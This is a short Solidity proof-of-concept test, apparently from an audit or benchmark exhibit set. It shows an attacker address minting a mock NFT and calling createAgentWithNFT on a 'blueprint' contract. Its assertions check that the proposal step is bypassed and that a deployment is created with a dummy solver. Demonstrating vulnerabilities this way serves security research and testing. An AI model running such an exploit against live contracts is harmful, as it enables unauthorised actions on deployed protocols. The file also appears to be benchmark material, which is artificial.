// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_128_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xA11CE);
        _attacker(attacker);
        _protocol(address(blueprint));

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        uint256 tokenId = 1;
        nft.mint(attacker, tokenId);

        bytes32 pid = keccak256("attacker-project");
        string memory proposal = "base64Proposal";
        string memory url = "https://app.crestal.network";

        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithNFT(pid, proposal, attacker, url, tokenId);

        (address solver, bytes32 proposalID, bytes32[] memory depIds) = blueprint.getProjectInfo(pid);
        assertEq(solver, address(0), "solver should be dummy");
        assertEq(proposalID, bytes32(0), "proposal bypassed");
        assertEq(depIds.length, 1, "deployment created");
        assertEq(depIds[0], requestID, "request id mismatch");
    }
}
